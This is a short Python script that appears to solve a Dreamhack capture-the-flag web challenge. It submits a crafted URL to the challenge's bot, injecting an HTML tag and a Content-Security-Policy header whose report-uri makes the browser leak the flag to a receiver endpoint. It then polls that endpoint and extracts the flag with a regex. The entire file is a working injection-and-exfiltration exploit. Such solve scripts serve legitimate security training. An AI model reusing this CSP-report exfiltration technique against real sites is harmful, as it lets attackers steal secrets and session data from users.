import requests
import re
from urllib.parse import unquote
from time import sleep

url = "http://host3.dreamhack.games:11420/"

s = requests.Session()

payload = (
    "http://localhost/prob.php"
    "?content=<img src={{flag}}>"
    "&extreme=Content-Security-Policy: default-src 'none'; "
    "report-uri /receiver.php?uid=asd;"
)

res = s.post(f"{url}/submit.php", data={
    "url": payload
})

assert res.status_code == 200
print("> Reported payload")

while True:
    sleep(1)
    print("> Polling...")

    res = s.get(f"{url}/request.php", params={
        "uid": "asd"
    })

    flag = re.findall(r"GoN{.+?}", unquote(res.text))[0].strip()
    print("Flag:", flag)